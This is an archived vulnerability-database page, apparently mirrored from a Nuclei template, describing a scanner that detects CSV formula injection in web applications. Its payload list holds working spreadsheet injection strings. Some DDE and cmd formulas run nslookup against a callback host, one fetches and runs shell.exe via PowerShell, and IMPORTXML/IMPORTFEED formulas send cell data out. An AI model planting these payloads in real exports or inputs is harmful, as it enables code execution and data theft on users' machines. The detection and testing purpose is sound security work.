---
title: 'csv-injection: CSV Injection Detection'
cve: ''
severity: 中危
type: ''
vendor: ''
product: csv
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/injection/csv-injection.yaml
biupoc_url: https://poc.biu.life/ti/lDM3_DDEDwEiEiSDOPun1M1AWde6FIxR7c4eEsrzMyamzkkIF8FOOhLTsXO6H5rw77cr
references:
- https://owasp.org/www-community/attacks/CSV_Injection
- https://github.com/payload-box/csv-injection-payload-list
- https://github.com/OWASP/www-project-web-security-testing-guide/blob/master/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/21-Testing_for_CSV_Injection.md
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CSV%20Injection/README.md
- https://security.stackexchange.com/questions/279321/preventing-csv-injection
- https://www.vectra.ai/blog/csv-injection-in-azure-logs
- https://itnext.io/csv-formula-injection-security-for-web-application-developers-4e1c2e2a64fa
- https://www.aptive.co.uk/blog/what-is-csv-injection/
- https://www.veracode.com/blog/secure-development/data-extraction-command-execution-csv-injection/
- https://www.usenix.org/system/files/woot25-karl.pdf
- https://patchstack.com/articles/patchstack-weekly-what-is-csv-injection/
- https://rhinosecuritylabs.com/aws/cloud-security-csv-injection-aws-cloudtrail/
---

# csv-injection: CSV Injection Detection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lDM3_DDEDwEiEiSDOPun1M1AWde6FIxR7c4eEsrzMyamzkkIF8FOOhLTsXO6H5rw77cr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：csv
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A CSV injection detection template to identify and prevent CSV injection vulnerabilities by using various payloads that could be interpreted as formulas by spreadsheet applications.

## PoC

```yaml
id: csv-injection

info:
  name: CSV Injection Detection
  author: DhiyaneshDK,ritikchaddha
  severity: medium
  description: |
    A CSV injection detection template to identify and prevent CSV injection vulnerabilities by using various payloads that could be interpreted as formulas by spreadsheet applications.
  tags: dast,csv,oast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      csv_fuzz:
        - "class.module.classLoader.resources.context.configFile=http://{{interactsh-url}}"
        - 'DDE ("cmd";"/C nslookup{{interactsh-url}}";"!A0")A0'
        - "@SUM(1+9)*cmd|' /C nslookup{{interactsh-url}}'!A0"
        - "=10+20+cmd|' /C nslookup{{interactsh-url}}'!A0"
        - "=cmd|' /C nslookup{{interactsh-url}}'!'A1'"
        - "=cmd|'/C powershell IEX(wget{{interactsh-url}}/shell.exe)'!A0"
        - '=IMPORTXML(CONCAT("http://{{interactsh-url}}", CONCATENATE(A2:E2)), "//a/a10")'
        - '=IMPORTFEED(CONCAT("http://{{interactsh-url}}/123.txt?v=", CONCATENATE(A2:E2)))'
        - '=IMPORTHTML (CONCAT("http://{{interactsh-url}}/123.txt?v=", CONCATENATE(A2:E2)),"table",1)'
        - '=IMAGE("https://{{interactsh-url}}/images/srpr/logo3w.png")'

    fuzzing:
      - part: query
        type: replace # replaces existing parameter value with fuzz payload
        mode: multiple # replaces all parameters value with fuzz payload
        fuzz:
          - '{{csv_fuzz}}'

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the HTTP Interaction
        words:
          - "http"

      - type: word
        part: header
        words:
          - "text/csv"
          - "application/csv"
          - "application/vnd.ms-excel"
# digest: 480a0045304302204b04df532ec328b11991f3ce6db6e0f23ecf716ea56920967543344970fa6a63021f625b58f16210ea97db1831d0ba77a0c027c8687c9b4f9bca4ad0fdc0e0fc1f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_csv-injection-csv-injection-detection.yaml`](../../pocs/2025/2025_csv-injection-csv-injection-detection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/injection/csv-injection.yaml
- https://owasp.org/www-community/attacks/CSV_Injection
- https://github.com/payload-box/csv-injection-payload-list
- https://github.com/OWASP/www-project-web-security-testing-guide/blob/master/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/21-Testing_for_CSV_Injection.md
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CSV%20Injection/README.md
- https://security.stackexchange.com/questions/279321/preventing-csv-injection
- https://www.vectra.ai/blog/csv-injection-in-azure-logs
- https://itnext.io/csv-formula-injection-security-for-web-application-developers-4e1c2e2a64fa
- https://www.aptive.co.uk/blog/what-is-csv-injection/
- https://www.veracode.com/blog/secure-development/data-extraction-command-execution-csv-injection/
- https://www.usenix.org/system/files/woot25-karl.pdf
- https://patchstack.com/articles/patchstack-weekly-what-is-csv-injection/
- https://rhinosecuritylabs.com/aws/cloud-security-csv-injection-aws-cloudtrail/
